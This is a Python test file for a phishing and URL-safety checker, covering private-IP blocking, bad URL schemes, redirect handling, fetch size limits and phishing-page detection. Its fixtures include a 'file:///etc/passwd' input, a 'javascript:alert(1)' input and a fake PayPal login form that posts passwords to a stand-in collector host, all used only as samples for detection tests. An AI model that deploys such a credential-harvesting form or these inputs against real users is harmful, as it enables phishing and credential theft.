"""Security and Layer 2/3 tests (all offline using mocks — never hits live phishing URLs)."""

from unittest.mock import MagicMock, patch

import domain_check
import page_check


def test_blocks_private_and_local_ips():
    for ip in ["127.0.0.1", "10.0.0.5", "192.168.1.1", "172.16.0.1", "169.254.169.254", "::1"]:
        assert domain_check.is_blocked_ip(ip) is True
    assert domain_check.is_blocked_ip("93.184.216.34") is False


def test_validate_safe_url_blocks_bad_schemes():
    for bad in ["file:///etc/passwd", "ftp://example.com", "javascript:alert(1)", ""]:
        is_safe, _, error, _ = domain_check.validate_safe_url(bad)
        assert is_safe is False
        assert error


def test_validate_safe_url_blocks_loopback_literal():
    is_safe, _, error, _ = domain_check.validate_safe_url("http://127.0.0.1:8000/secret")
    assert is_safe is False
    assert "Blocked" in error


def test_fetch_raw_html_blocks_redirect_to_private_ip():
    redirect_resp = MagicMock()
    redirect_resp.status_code = 302
    redirect_resp.headers = {"Location": "http://127.0.0.1/internal"}
    redirect_resp.close = MagicMock()

    def fake_validate(url):
        if "127.0.0.1" in url:
            return False, url, "Blocked non-public IP address: 127.0.0.1", []
        return True, url, None, ["93.184.216.34"]

    with patch("page_check.validate_safe_url", side_effect=fake_validate), patch(
        "page_check.requests.get", return_value=redirect_resp
    ):
        result = page_check.fetch_raw_html("https://public.example/start")

    assert result["status"] == "unknown"
    assert "Blocked" in result["error"]


def test_fetch_raw_html_respects_max_bytes():
    big_html = b"<html><body>" + (b"A" * 5000) + b"</body></html>"
    resp = MagicMock()
    resp.status_code = 200
    resp.headers = {"Content-Type": "text/html; charset=utf-8"}
    resp.encoding = "utf-8"
    resp.iter_content = MagicMock(return_value=[big_html[:2048], big_html[2048:]])
    resp.close = MagicMock()

    with patch(
        "page_check.validate_safe_url",
        return_value=(True, "https://public.example", None, ["93.184.216.34"]),
    ), patch("page_check.requests.get", return_value=resp):
        result = page_check.fetch_raw_html("https://public.example", max_bytes=1024)

    assert result["status"] == "ok"
    assert result["truncated"] is True
    assert len(result["html"]) == 1024


def test_analyze_html_detects_password_external_form_and_brand_mismatch():
    html = """
    <html>
      <head><title>PayPal Security Verification</title></head>
      <body>
        <h1>Sign in to PayPal</h1>
        <form action="https://evil-collector.net/steal" method="post">
          <input type="text" name="email" />
          <input type="password" name="pass" />
        </form>
      </body>
    </html>
    """
    analysis = page_check.analyze_html(html, "https://fake-login-portal.example/verify")
    assert analysis["has_password_field"] is True
    assert analysis["password_field_count"] == 1
    assert analysis["external_form_actions"] == ["https://evil-collector.net/steal"]
    assert "paypal" in analysis["brand_mismatches"]


def test_analyze_html_no_brand_mismatch_on_official_domain():
    html = "<html><head><title>PayPal Login</title></head><body><h1>PayPal</h1></body></html>"
    analysis = page_check.analyze_html(html, "https://www.paypal.com/signin")
    assert analysis["brand_mismatches"] == []


def test_check_domain_returns_unknown_when_blocked():
    result = domain_check.check_domain("http://localhost:8080/test")
    assert result["status"] == "unknown"
    assert result["whois"]["status"] == "unknown"
    assert result["ssl"]["status"] == "unknown"
